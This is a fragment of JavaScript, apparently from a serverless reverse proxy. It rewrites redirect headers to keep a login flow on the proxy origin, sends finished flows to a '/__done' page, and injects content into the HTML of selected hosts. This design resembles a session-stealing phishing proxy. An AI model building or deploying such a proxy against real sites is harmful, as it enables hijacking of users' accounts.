    /* -------- keep the end of the flow on the proxy -------- */
    const loc = out.get("location");
    if (loc) {
      try {
        const t = new URL(loc, `https://${host}${p}`);
        if (ALLOWED_SET.has(t.hostname)) {
          out.set("location", `${origin}/__h/${t.hostname}${t.pathname}${t.search}`);
        } else if (LANDING.has(t.hostname)) {
          out.set("location", `${origin}/__done`);
        } else {
          out.set("location", t.toString());
        }
      } catch {}
    }

    const ct = (res.headers.get("content-type") || "").toLowerCase();

    if (ct.includes("text/html")) {
      const html = await res.text();
      return new Response(rewriteHtml(html, origin, INJECT_HOSTS.has(host)),
        { status: res.status, headers: out });
    }

    if (ct.includes("javascript") || ct.includes("css")) {
      return new Response(rewriteUrls(await res.text(), origin),
        { status: res.status, headers: out });
    }

    return new Response(res.body, { status: res.status, headers: out });
  }
};
